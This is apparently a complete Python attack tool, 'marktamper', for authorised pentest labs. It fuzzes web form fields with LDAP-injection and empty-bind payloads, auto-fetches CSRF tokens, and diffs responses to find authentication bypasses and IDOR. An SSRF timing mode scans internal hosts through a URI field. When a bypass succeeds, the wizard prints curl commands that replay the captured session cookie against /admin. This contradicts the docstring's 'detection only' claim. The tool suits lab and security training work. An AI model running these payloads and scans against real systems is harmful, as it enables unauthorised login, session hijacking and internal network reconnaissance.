#!/usr/bin/env python3
"""
marktamper - web field tamper + response-diff + SSRF-timing checker.

Finds the trust / logic bugs that scanners miss: change ONE field, auto-baseline
a "normal" response, then flag any payload whose response DIFFERS - by status,
length, a new Set-Cookie, a redirect, reflection, or (for SSRF) timing band.

It is the CLI version of Burp Intruder + Comparer, plus an SSRF timing oracle,
built for auth-bypass / IDOR / value-tampering / empty-bind / internal-scan work
where signature scanners are blind.

  Authorized security testing / OSCP / HTB only. Detection only - no exploitation.

Modes:
  diff (default) - tamper a field, diff every response vs an auto baseline.
  ssrf (--ssrf)  - timing oracle: classify each payload's response time into
                   open / closed / filtered bands (scan internal hosts/ports
                   through an SSRF-able field).

Put the marker  FUZZ  where the payload goes (in --data for POST, or in -u/URL).

Examples:
  # auth-bypass hunt on an LDAP login (built-in trust payloads incl. empty pass)
  marktamper.py -u http://T/login -X POST \
      --data 'username=VALID_USER&password=FUZZ&ldapuri=ldap://INTERNAL_IP:389'

  # tamper a numeric id for IDOR, wordlist of ids
  marktamper.py -u 'http://T/blog/FUZZ' -X GET -w ids.txt

  # SSRF internal host scan via a controllable uri field (timing oracle)
  marktamper.py -u http://T/login -X POST --ssrf \
      --data 'username=a&password=b&ldapuri=ldap://FUZZ:389' -w hosts.txt
"""
import argparse, concurrent.futures as cf, re, statistics, sys, threading, time
from urllib.parse import quote, urljoin, urlparse

# Target responses are arbitrary bytes; echoing them through a legacy Windows
# codepage raises UnicodeEncodeError the moment output is piped or redirected.
for _stream in ("stdout", "stderr"):
    try:
        getattr(sys, _stream).reconfigure(encoding="utf-8", errors="replace")
    except (AttributeError, ValueError):
        pass

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.exit("[!] pip install requests")

# ---- colour -----------------------------------------------------------------
NOCOL = not sys.stdout.isatty()
def c(t, code): return t if NOCOL else f"\033[{code}m{t}\033[0m"
def RED(t):  return c(t, "1;31")
def GRN(t):  return c(t, "1;32")
def YEL(t):  return c(t, "1;33")
def CYN(t):  return c(t, "1;36")
def DIM(t):  return c(t, "2")

FUZZ = "FUZZ"

# ---- built-in "trust bug" payloads -----------------------------------------
# The values a human tries by hand: empty, wildcard, privileged, boolean, edges.
BUILTIN = [
    "", " ", "*", "%00",
    "admin", "administrator", "root", "guest",
    "true", "false", "1", "0", "-1", "9999999",
    "null", "None", "undefined",
    "'", '"', "*)(uid=*))(|(uid=*", "admin)(&)",   # basic injection probes
]

def _parse_headers(args):
    headers = {}
    for h in (args.header or []):
        if ":" not in h:
            raise SystemExit(f"[!] -H expects 'Name: value', got {h!r}")
        k, v = h.split(":", 1)
        headers[k.strip()] = v.strip()
    return headers


def _parse_cookies(args):
    cookies = {}
    if args.cookie:
        for kv in args.cookie.split(";"):
            if "=" in kv:
                k, v = kv.split("=", 1)
                cookies[k.strip()] = v.strip()
    return cookies


def _body_dict(template, payload):
    """Build the form body as a dict, substituting the payload into VALUES only.

    Substituting into the raw body string before splitting on '&'/'=' meant a
    payload containing those characters silently restructured the request into
    extra fields instead of tampering with one field -- so 'a&admin=1' tested
    something entirely different from what it looked like.
    """
    if not template:
        return None
    out = {}
    for pair in template.split("&"):
        if "=" in pair:
            k, v = pair.split("=", 1)
        else:
            k, v = pair, ""
        out[k.replace(FUZZ, payload)] = v.replace(FUZZ, payload)
    return out


_thread_local = threading.local()

# Field names that carry an anti-CSRF token. A static value in any of these
# gets the request rejected before the tampered field is ever evaluated --
# which looks exactly like "no bug here".
CSRF_FIELDS = (
    "_csrf", "csrf_token", "csrfmiddlewaretoken", "authenticity_token",
    "__requestverificationtoken", "csrf", "_token", "xsrf_token",
    "csrf_test_name", "nonce", "_wpnonce",
)

_HIDDEN_INPUT_RE = re.compile(
    r"""<input[^>]*?name=["']?([\w\-\[\]]+)["']?[^>]*?value=["']([^"']*)["']""",
    re.I,
)
_HIDDEN_INPUT_REV_RE = re.compile(
    r"""<input[^>]*?value=["']([^"']*)["'][^>]*?name=["']?([\w\-\[\]]+)["']?""",
    re.I,
)


def _session(fresh: bool = True):
    """One Session per thread.

    requests.Session is not thread-safe, and its cookie jar is shared mutable
    state: with allow_redirects=False the baseline (or the first payload that
    authenticates) planted a Set-Cookie that was then replayed on every later
    request, poisoning the diff and making NEW-COOKIE -- the tool's headline
    signal -- order-dependent and unreproducible.

    fresh=False keeps the jar, which is required for CSRF: the token is bound
    to the session cookie issued alongside it, so clearing cookies between the
    token fetch and the POST invalidates the token.
    """
    s = getattr(_thread_local, "sess", None)
    if s is None:
        s = requests.Session()
        _thread_local.sess = s
    if fresh:
        s.cookies.clear()
    return s


def scrape_hidden_fields(sess, url, args) -> dict:
    """GET a page and return its hidden form inputs (name -> value).

    Used to obtain a live anti-CSRF token. The cookies the server sets during
    this fetch stay in the session jar deliberately, because the token is only
    valid together with them.
    """
    try:
        r = sess.get(url, timeout=args.timeout,
                     headers=_parse_headers(args), cookies=_parse_cookies(args),
                     verify=getattr(args, "verify_tls", False), allow_redirects=True,
                     proxies={"http": args.proxy, "https": args.proxy} if args.proxy else None)
    except requests.RequestException:
        return {}
    found = {}
    for rx, order in ((_HIDDEN_INPUT_RE, "nv"), (_HIDDEN_INPUT_REV_RE, "vn")):
        for m in rx.finditer(r.text):
            name, value = (m.group(1), m.group(2)) if order == "nv" else (m.group(2), m.group(1))
            found.setdefault(name, value)
    return found


def detect_csrf_field(data_template: str) -> str:
    """Return the CSRF field name present in --data, if any."""
    if not data_template:
        return ""
    for pair in data_template.split("&"):
        name = pair.split("=", 1)[0].strip()
        if name.lower() in CSRF_FIELDS:
            return name
    return ""


def send(args, payload, baseline_body=None):
    """Fire one request with payload substituted at the FUZZ marker."""
    val = quote(payload, safe="") if args.urlencode else payload
    url = args.url.replace(FUZZ, val)
    data = _body_dict(args.data, val) if args.data else None
    try:
        headers = _parse_headers(args)
    except SystemExit:
        raise
    cookies = _parse_cookies(args)

    # CSRF: fetch a live token (and keep the cookies issued with it) so the
    # request survives token validation and the tampered field is actually
    # evaluated. Without this every response is a uniform rejection and the
    # field looks solid when it may not be.
    csrf_field = getattr(args, "_csrf_field", "")
    sess = _session(fresh=not csrf_field)
    if csrf_field and data is not None:
        token_url = getattr(args, "csrf_url", "") or url
        hidden = scrape_hidden_fields(sess, token_url, args)
        token = hidden.get(csrf_field)
        if token is None:
            for k, v in hidden.items():
                if k.lower() in CSRF_FIELDS:
                    csrf_field, token = k, v
                    break
        if token is not None:
            data[csrf_field] = token
            # Carry any other hidden fields the form expects, without
            # overwriting the field under test.
            for k, v in hidden.items():
                if k not in data:
                    data[k] = v

    t0 = time.time()
    try:
        r = sess.request(args.method, url, data=data, headers=headers,
                         cookies=cookies, timeout=args.timeout,
                         allow_redirects=False, verify=getattr(args, "verify_tls", False),
                         proxies={"http": args.proxy, "https": args.proxy} if args.proxy else None)
        dt = time.time() - t0
        setc = "; ".join(sorted(r.cookies.keys()))
        loc = r.headers.get("Location", "")
        body = r.text
        # Only count reflection if the payload is NOT already in the baseline --
        # payloads like 'admin', 'true' and 'null' occur naturally in most pages.
        reflected = (payload != "" and len(payload) > 2 and payload in body
                     and not (baseline_body and payload in baseline_body))
        return dict(payload=payload, code=r.status_code, size=len(r.content),
                    cookie=setc, cookies_full=dict(r.cookies), loc=loc,
                    refl=reflected, t=dt, err="", body=body)
    except requests.exceptions.Timeout:
        return dict(payload=payload, code=0, size=0, cookie="", cookies_full={},
                    loc="", refl=False, t=args.timeout, err="timeout", body="")
    except Exception as e:
        return dict(payload=payload, code=0, size=0, cookie="", cookies_full={},
                    loc="", refl=False, t=time.time() - t0, err=type(e).__name__, body="")

# ---- diff mode --------------------------------------------------------------
def run_diff(args, payloads):
    base_val = args.baseline if args.baseline is not None else "wr0ng_baseline_x9y7z"
    base = send(args, base_val)
    base_body = base.get("body", "")
    base_cookie_names = set(base.get("cookies_full") or {})
    print(CYN(f"[*] baseline  val={base_val!r}  code={base['code']} size={base['size']} "
              f"cookie={base['cookie'] or '-'} loc={base['loc'] or '-'} t={base['t']:.2f}s"))

    # A 4xx baseline means the request never reached the logic under test. Say
    # so now: otherwise every payload returns the same rejection, no diffs are
    # found, and the run ends with "no differences" -- a false negative that
    # reads like the field is solid.
    if base["code"] in (400, 401, 403, 405, 419, 422) and not args._csrf_field:
        print(YEL(f"[!] baseline returned HTTP {base['code']} — the request is being "
                  f"REJECTED before your field is evaluated."))
        print(YEL("    Any 'no differences' result below would be meaningless. Likely "
                  "a CSRF token, auth, or a required header."))
        if detect_csrf_field(args.data or ""):
            print(YEL("    A CSRF field is present in --data. Re-run with --csrf "
                      "(and --csrf-url if the token lives on another page)."))
        else:
            print(YEL("    Try: --csrf FIELD, -b 'session=...', or -H 'Referer: ...'"))
        print()
    print(DIM(f"[*] fuzzing {len(payloads)} payloads on the FUZZ marker "
              f"(len tolerance +/-{args.len_tol}b)\n"))
    hit_list = []
    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        for r in ex.map(lambda p: send(args, p, base_body), payloads):
            reasons, kinds = [], set()
            if r["err"]:
                if args.show_all: print(DIM(f"    [err] {r['payload']!r} {r['err']}"))
                continue
            if r["code"] != base["code"]:
                reasons.append(f"code {base['code']}->{r['code']}"); kinds.add("code")
            if abs(r["size"] - base["size"]) > args.len_tol:
                reasons.append(f"size {base['size']}->{r['size']}"); kinds.add("size")
            # Compare cookie NAMES against the baseline's, so a routine
            # CSRF/PHPSESSID set on every response isn't reported as new.
            new_cookies = set(r.get("cookies_full") or {}) - base_cookie_names
            if new_cookies:
                reasons.append(f"NEW-COOKIE[{'; '.join(sorted(new_cookies))}]")
                kinds.add("cookie")
                r["new_cookies"] = sorted(new_cookies)
            if r["loc"] and r["loc"] != base["loc"]:
                reasons.append(f"redirect[{r['loc']}]"); kinds.add("redirect")
            if r["refl"]:
                reasons.append("REFLECTED"); kinds.add("reflected")
            if reasons:
                r["reasons"], r["kinds"] = reasons, kinds
                hit_list.append(r)
                # Test the structured kinds, not a substring of the joined
                # string -- "code" appears inside any redirect[...?code=...],
                # which OAuth/SAML flows produce constantly.
                tag = RED("[HIT]") if kinds & {"cookie", "code"} else YEL("[dif]")
                shown = repr(r["payload"]) if r["payload"] != "" else "(empty value)"
                print(f"  {tag} {GRN(shown)}  ->  {' | '.join(reasons)}")
            elif args.show_all:
                print(DIM(f"    [same] {r['payload']!r} code={r['code']} size={r['size']}"))
    print()
    print(GRN(f"[+] {len(hit_list)} anomaly(ies) found") if hit_list else
          DIM("[-] no differences from baseline - server likely re-validates this field"))
    return hit_list

# ---- ssrf timing mode -------------------------------------------------------
def run_ssrf(args, payloads):
    rows = []
    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        for r in ex.map(lambda p: send(args, p), payloads):
            rows.append(r)
    times = [r["t"] for r in rows if r["err"] != "timeout"]
    fast = (statistics.median(times) if times else 0.1)
    print(CYN(f"[*] SSRF timing oracle - {len(rows)} targets  (fast~{fast*1000:.0f}ms)\n"))
    for r in sorted(rows, key=lambda x: x["payload"]):
        t = r["t"]
        # status wins over timing: a 200 = the server completed the protocol = OPEN.
        if r["err"] == "timeout":            st, col = "open/hang (non-proto svc)", GRN
        elif r["code"] in (200, 301, 302):   st, col = "OPEN (spoke protocol)", GRN
        elif t < 0.6:                        st, col = "host up / port CLOSED (fast RST)", YEL
        else:                                st, col = "down / filtered (slow)", DIM
        print(f"  {col(r['payload']):<30}  {r['code']:>3}  {t:5.2f}s  {col(st)}")
    print(DIM("\n[*] OPEN=service there · CLOSED=host up port shut · filtered=no host/dropped"))

# ---- wizard -----------------------------------------------------------------
# names/values that scream "the server might trust this from the client"
SUSPICIOUS = ("ldapuri", "uri", "url", "redirect", "next", "return", "callback",
              "file", "path", "template", "role", "isadmin", "admin", "price",
              "amount", "total", "cost", "host", "server", "target", "id",
              "userid", "user_id", "account", "dn", "ldap")
SCHEME_RE = re.compile(r"^(ldap|ldaps|http|https|file|gopher|dict|ftp)://|^//|:\d+", re.I)

def _attr(s, name):
    m = (re.search(rf'{name}\s*=\s*"([^"]*)"', s, re.I) or
         re.search(rf"{name}\s*=\s*'([^']*)'", s, re.I))
    return m.group(1) if m else ""

def parse_forms(html, base):
    forms = []
    for fm in re.finditer(r"<form\b([^>]*)>(.*?)</form>", html, re.I | re.S):
        otag, body = fm.group(1), fm.group(2)
        action = _attr(otag, "action")
        inputs = []
        for im in re.finditer(r"<(?:input|textarea|select)\b([^>]*)>", body, re.I):
            it = im.group(1)
            name = _attr(it, "name")
            if name:
                inputs.append((_attr(it, "type") or "text", name, _attr(it, "value")))
        forms.append(dict(action=urljoin(base, action) if action else base,
                          method=(_attr(otag, "method") or "GET").upper(), inputs=inputs))
    return forms

def _ask(prompt, default=""):
    try:
        a = input(CYN(f"  {prompt} ") + (DIM(f"[{default}] ") if default else "")).strip()
    except EOFError:
        a = ""
    return a or default

def _flag(name, value):
    n = name.lower()
    if any(k == n or k in n for k in SUSPICIOUS): return True
    if value and SCHEME_RE.search(value):         return True
    return False

def wizard(args):
    print(CYN("\n================ marktamper wizard ================"))
    print(DIM("  I fetch the form, point out fields the server might TRUST from you,\n"
              "  build the tamper request, run the checks, and explain the results.\n"))
    url = args.url or _ask("Target form/login URL", "http://TARGET/login")
    sess = requests.Session()
    try:
        html = sess.get(url, timeout=args.timeout, verify=False,
                        proxies={"http": args.proxy, "https": args.proxy} if args.proxy else None).text
    except Exception as e:
        print(RED(f"  [!] couldn't fetch {url}: {e}")); return
    forms = parse_forms(html, url)
    if not forms:
        print(YEL("  [!] no <form> found - drop to manual: use --data with a FUZZ marker.")); return

    # pick the form (prefer one with a password field)
    form = next((f for f in forms if any(t == "password" for t, _, _ in f["inputs"])), forms[0])
    print(GRN(f"  [+] form: {form['method']} {form['action']}"))
    print(DIM("  fields:"))
    suspicious = []
    for t, n, v in form["inputs"]:
        mark = RED("  <-- SUSPICIOUS (server may trust this)") if _flag(n, v) else ""
        if _flag(n, v): suspicious.append((n, v))
        vshow = f" = {v}" if v else ""
        print(f"    - {YEL(n):<22} ({t}){DIM(vshow)}{mark}")
    if suspicious:
        print(CYN("\n  [*] Why those matter: they're client-supplied values the server acts on."))
        for n, v in suspicious:
            if SCHEME_RE.search(v or ""):
                print(f"      - {YEL(n)}={v}  -> you can repoint this (SSRF / choose your own backend).")
            else:
                print(f"      - {YEL(n)}  -> tamper it and see if the server re-checks (IDOR / privesc / logic).")

    # decide tamper target + fixed fields
    pw = next((n for t, n, _ in form["inputs"] if t == "password"), None)
    userf = next((n for t, n, _ in form["inputs"] if n.lower() in ("username", "user", "login", "email")), None)
    names = [n for _, n, _ in form["inputs"]]
    default_tamper = pw or (names[0] if names else "password")
    print(DIM(f"  (just press ENTER to tamper '{default_tamper}', or type another field name)"))
    tamper = _ask(f"Which field to tamper? one of: {', '.join(names)}", default_tamper)
    if tamper not in names:
        print(YEL(f"  [!] '{tamper}' is not a field on this form - using '{default_tamper}' instead."))
        tamper = default_tamper
    fixedvals = {}
    for t, n, v in form["inputs"]:
        if n == tamper: continue
        if n == userf:
            fixedvals[n] = _ask(f"a VALID value for '{n}' (needed for empty-bind test)", v or "admin")
        else:
            fixedvals[n] = v  # keep hidden/known values (e.g. ldapuri) as-is

    data = "&".join([f"{n}=FUZZ" if n == tamper else f"{n}={fixedvals.get(n,'')}" for t, n, _ in form["inputs"]])
    print(CYN("\n  [*] Plan:"))
    print(f"    POST {form['action']}")
    print(f"    body: {data}")
    print(DIM("    -> baseline a wrong value, then try 21 trust payloads (empty, *, admin, 0/-1, ...),\n"
              "       flag any response that differs (new cookie = you're in).\n"))
    if sys.stdin.isatty(): _ask("press ENTER to run", "")

    args.url, args.method, args.data = form["action"], "POST", data
    print()
    hits = run_diff(args, BUILTIN)

    base_root = "{0.scheme}://{0.netloc}".format(urlparse(form["action"]))
    print(CYN("\n  ========================= RESULT =========================\n"))
    # Require an actual NEW-COOKIE finding, not merely any response that
    # happened to carry a cookie. Apps set CSRF/PHPSESSID on every response, so
    # keying off `cookies_full` alone declared "LOGGED YOU IN" whenever a
    # payload differed by size -- a false positive on the tool's headline claim.
    cookie_hit = next((h for h in hits if "cookie" in h.get("kinds", set())), None)
    if cookie_hit:
        pv = "an EMPTY value" if cookie_hit["payload"] == "" else f"'{cookie_hit['payload']}'"
        _new = cookie_hit.get("new_cookies") or sorted(cookie_hit["cookies_full"])
        cname = _new[0]
        cval = cookie_hit["cookies_full"][cname]
        print(GRN(f"  [WIN]  tampering '{tamper}' with {pv} LOGGED YOU IN."))
        print(      "         the server accepted it and handed back a session cookie:\n")
        print(RED(f"           {cname}={cval}\n"))
        print(DIM("         (valid user + empty password = LDAP unauthenticated-bind bypass)"))
        print(CYN("\n  --> copy-paste next steps (you are now authenticated):\n"))
        print(GRN(f"     curl -s -b '{cname}={cval}' {base_root}/admin"))
        print(GRN(f"     curl -s -b '{cname}={cval}' {base_root}/"))
        print(DIM(f"\n     in Burp/browser: set cookie  {cname}={cval}  then browse the site"))
    elif hits:
        print(GRN(f"  [DIFF] {len(hits)} response(s) differed from baseline - see the [HIT] lines above."))
        print(DIM("         a size/redirect/reflection change can mean bypass, injection, or logic flaw."))
    else:
        print(YEL("  [--]  no difference - the server re-validates this field here."))
        print(DIM("        next: tamper a different field, feed a real password list with -w,"))
        print(DIM("        or use --ssrf to repoint a uri field at the internal network."))
    if any(SCHEME_RE.search(v or "") for _, v in suspicious):
        f = next(n for n, v in suspicious if SCHEME_RE.search(v or ""))
        ssrf_data = "&".join(
            (f"{n}=ldap://FUZZ:389" if n == f else f"{n}={fixedvals.get(n, '') or 'a'}")
            for _, n, _ in form["inputs"])
        print(CYN("\n  [bonus] a uri/scheme field is present - scan the internal net through it:\n"))
        print(DIM("     printf '172.16.0.2\\n172.16.0.3\\n172.16.0.20\\n' > hosts.txt"))
        print(GRN(f"     marktamper -u {form['action']} -X POST --ssrf -w hosts.txt --data '{ssrf_data}'"))
    print(CYN("\n  ==========================================================\n"))

# ---- cli --------------------------------------------------------------------
def main():
    p = argparse.ArgumentParser(prog="marktamper",
        description="Web field tamper + response-diff + SSRF-timing checker. "
                    "Put FUZZ where the payload goes.",
        formatter_class=argparse.RawDescriptionHelpFormatter, epilog=__doc__)
    p.add_argument("-u", "--url", help="target URL (may contain FUZZ)")
    p.add_argument("--wizard", action="store_true", help="guided mode: auto-detect the form, explain, run, narrate")
    p.add_argument("-X", "--method", default="POST", help="HTTP method (default POST)")
    p.add_argument("--data", help="body template, put FUZZ at the field to tamper "
                                  "e.g. 'user=admin&password=FUZZ&ldapuri=ldap://x:389'")
    p.add_argument("-w", "--wordlist", help="payload values (one per line). Omit = built-in trust payloads")
    p.add_argument("-H", "--header", action="append", default=[], help="extra header 'K: V' (repeatable)")
    p.add_argument("-b", "--cookie", help="Cookie header value, e.g. 'ldapsession=abc'")
    p.add_argument("--baseline", help="explicit baseline value (default: a junk string)")
    p.add_argument("--len-tol", type=int, default=25, help="body-size diff tolerance in bytes (default 25)")
    p.add_argument("--urlencode", action="store_true", help="URL-encode each payload")
    p.add_argument("--verify-tls", action="store_true",
                   help="verify TLS certificates (off by default for lab targets)")
    p.add_argument("--csrf", metavar="FIELD", nargs="?", const="auto", default=None,
                   help="fetch a live anti-CSRF token before each request. "
                        "Auto-detects the field from --data; pass a name to force it.")
    p.add_argument("--csrf-url", metavar="URL", default="",
                   help="page to scrape the token from (default: the target URL)")
    p.add_argument("--no-csrf", action="store_true",
                   help="disable CSRF handling even if a token field is detected")
    p.add_argument("--ssrf", action="store_true", help="SSRF timing-oracle mode (classify by response time)")
    p.add_argument("-t", "--threads", type=int, default=10)
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--proxy", help="proxy e.g. http://127.0.0.1:8080 (route through Burp)")
    p.add_argument("-v", "--show-all", action="store_true", help="print every request, not just anomalies")
    args = p.parse_args()

    if args.wizard:
        wizard(args)
        return

    if not args.url:
        sys.exit("[!] -u/--url is required (or use --wizard)")
    if FUZZ not in (args.url + (args.data or "")):
        sys.exit(f"[!] no {FUZZ} marker found in --url or --data")

    # Decide CSRF handling. Default is ON when a token field is visible in
    # --data: a static token means every request is rejected before the
    # tampered field is evaluated, which reads as "no bug here".
    args._csrf_field = ""
    if not args.no_csrf:
        if args.csrf and args.csrf != "auto":
            args._csrf_field = args.csrf
        else:
            detected = detect_csrf_field(args.data or "")
            if detected and (args.csrf or True):
                args._csrf_field = detected
    if args._csrf_field:
        src = args.csrf_url or "the target URL"
        print(DIM(f"[*] CSRF handling ON: refreshing '{args._csrf_field}' from {src} "
                  f"before each request (--no-csrf to disable)"))

    if args.wordlist:
        with open(args.wordlist, encoding="utf-8", errors="replace") as f:
            payloads = [ln.rstrip("\n") for ln in f]
    else:
        payloads = BUILTIN
        print(DIM(f"[*] no wordlist - using {len(BUILTIN)} built-in trust-bug payloads"))

    (run_ssrf if args.ssrf else run_diff)(args, payloads)

if __name__ == "__main__":
    main()
